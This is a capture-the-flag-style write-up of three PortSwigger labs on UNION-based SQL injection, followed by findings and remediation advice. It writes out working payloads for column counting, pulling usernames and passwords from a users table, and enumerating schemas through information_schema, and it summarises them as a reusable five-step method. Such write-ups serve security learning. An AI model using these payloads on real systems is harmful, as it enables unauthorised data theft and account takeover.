# UNION-Based SQL Injection — From Column Count to Credential Theft

**Platform:** PortSwigger Web Security Academy · **Date:** November 2026
**Author:** [Jbali Aloui](https://github.com/aloui-sec)

> Three labs that build one methodology: determine the query shape, steal data from an
> arbitrary table, then discover the schema when the schema is unknown. This is the
> sequence that turns a `500 error` into `Critical — full credential disclosure`.

---

## 1. Why UNION matters

A syntax error proves an injection exists. It does not prove anything can be *read*.

`UNION` appends the result of a second `SELECT` to the first query's result set. If the
shape matches, the application renders those rows as if they were its own data — which
means the attacker can read any table the database user can reach.

Three constraints decide whether a UNION payload works:

| Constraint | Consequence if wrong |
|---|---|
| Same number of columns | `500` |
| Compatible column types | `500` |
| Correct `FROM` clause for the DBMS | `500` (Oracle only) |

**All three failures look identical from the outside.** That is why the next step is
always diagnostics, never guessing.

---

## 2. Lab 1 — Determining the number of columns

```sql
' ORDER BY 1--     -> 200
' ORDER BY 2--     -> 200
' ORDER BY 3--     -> 500
```

Three fails, two succeeds: the query returns **two columns**.

`ORDER BY` sorts the result set by a column index. If that index does not exist, the
database errors. It is cleaner than incrementing `UNION SELECT NULL...` and reading
error messages, because it changes nothing about the result set except ordering.

### Finding the string column

The injected row has to land in a column the page actually renders. Testing one
position at a time with a marker string:

```sql
' UNION SELECT 'abc',NULL--     -> no marker visible
' UNION SELECT NULL,'abc'--     -> "abc" rendered on the page
```

The second position is the one that reaches the HTML. Wrong type in the wrong column
produces a `500`; the marker confirms both position and type in one request.

---

## 3. Lab 2 — Retrieving data from other tables

Given knowledge of the schema, the payload is direct:

```
/filter?category=Corporate+gifts' UNION SELECT username,password FROM users--
```

```sql
SELECT * FROM products WHERE category = 'Corporate gifts'
UNION SELECT username,password FROM users   --' AND released = 1
```

### The mistake that cost a round trip

The first attempt omitted the trailing `--`:

```
... UNION SELECT password,username FROM users
```

```sql
... UNION SELECT password,username FROM users' AND released = 1
                                             ^ the original query's remainder
```

`500`. The original `' AND released = 1` is still attached to my `SELECT`, so the
statement is malformed. **Every UNION payload must be terminated** — the comment does
the terminating, not the injection.

### Reading the output

The extracted rows appear inside the product table's markup:

```html
<th>administrator</th>
<td>2gzc77uybe8f0jl2wm60</td>
```

Two rows of that table are the application's real products (`Com-Tool`, …); the injected
rows are mine. Distinguishing them matters: **check the HTML context** before calling
extracted text a finding.

The extracted credential authenticated straight into the administrative account.

**Impact:** the entire `users` table, credentials included.

---

## 4. Lab 3 — Discovering the schema

The previous lab handed over the table and column names. A real target does not.

Every mainstream DBMS exposes metadata tables describing its own structure:

| DBMS | Tables |
|---|---|
| MySQL / PostgreSQL / MSSQL | `information_schema.tables`, `information_schema.columns` |
| Oracle | `all_tables`, `all_tab_columns` |

### 4.1 Enumerate tables

```sql
' UNION SELECT table_name,NULL FROM information_schema.tables--
```

One table name stands out: `users_qumppz` — **randomised per instance**. Nothing about
this name could have been memorised or guessed; it had to be discovered.

On MySQL, scoping the query avoids a wall of system tables:

```sql
... FROM information_schema.tables WHERE table_schema=database()--
```

### 4.2 Enumerate columns

```sql
' UNION SELECT column_name,NULL FROM information_schema.columns
  WHERE table_name='users_qumppz'--
```

```
username_yrvecs
password_hzgruz
```

Also randomised. The lab is designed so that *knowing the table is not enough* — you
have to ask the database about itself.

### 4.3 Extract

```sql
' UNION SELECT username_yrvecs,password_hzgruz FROM users_qumppz--
```

Credentials recovered, administrator account compromised.

---

## 5. The reusable methodology

This five-step sequence works on MySQL, PostgreSQL and MSSQL against any injectable
query:

```
1. Column count      -> ' ORDER BY N--            until 500
2. String column     -> ' UNION SELECT 'abc',NULL--
3. Table names       -> information_schema.tables
4. Column names      -> information_schema.columns WHERE table_name='...'
5. Data              -> SELECT <cols> FROM <table>--
```

What changes between targets is only the metadata table names (Oracle) and the column
positions that render. What does not change is the order.

---

## 6. Findings

| # | Finding | Severity |
|---|---------|----------|
| 1 | UNION-based SQL injection permits reading arbitrary tables | Critical |
| 2 | `users` table exposed: usernames and plaintext passwords | Critical |
| 3 | Schema discovery possible through `information_schema` — no knowledge of the target required | Critical |
| 4 | Extracted credentials allow authentication as an administrator | Critical |
| 5 | Credentials stored in plaintext rather than a salted hash | High |

---

## 7. Remediation

1. **Parameterised queries.** Input is data, never syntax. This closes the entry point
   that every finding above depends on.
2. **Hash passwords with a memory-hard algorithm** (bcrypt, scrypt, Argon2) and a
   per-user salt. Even with injection, dumped credentials should be unusable.
3. **Least privilege for the database account.** The application's user should have no
   access to `information_schema` beyond its own schema, and no read access to tables
   it does not serve.
4. **Suppress database errors.** A `500` on a quote is both the detection signal and,
   in verbose setups, schema leakage.
5. **Don't render query results as page content.** The injected rows appeared inside
   the product listing because the response is built directly from the result set.
6. **Monitor for injection patterns** — repeated `UNION SELECT`, `information_schema`,
   and syntax-error spikes on a single parameter.

---

## 8. Lessons

1. **Every UNION payload needs a terminator.** A missing `--` looks exactly like a
   wrong column count.
2. **Three different mistakes produce the same `500`.** Diagnose in order: column
   count, then types, then DBMS `FROM` requirements.
3. **`ORDER BY` is the cheapest column counter.** One request per candidate index.
4. **Marker strings beat NULLs** when you need to know *where* output lands.
5. **Not knowing the schema is the normal case.** `information_schema` is the first
   thing to reach for on MySQL/Postgres/MSSQL — not a last resort.
6. **Randomised names defeat memorisation.** The lab's `users_qumppz` is a reminder
   that methodology scales and payloads do not.
7. **Confirm the HTML context before writing a finding.** Application text and
   extracted data can sit three lines apart in the same response.

---

## 9. References

- PortSwigger — [SQL injection UNION attacks](https://portswigger.net/web-security/sql-injection/union-attacks)
- PortSwigger — [Examining the database](https://portswigger.net/web-security/sql-injection/examining-the-database)
- MySQL Reference — `information_schema` tables
- OWASP — SQL Injection Prevention Cheat Sheet

---

<sub>Published as part of a public learning log. All labs were performed on
PortSwigger's intentionally vulnerable training environments. Credentials shown are
from disposable lab instances.</sub>
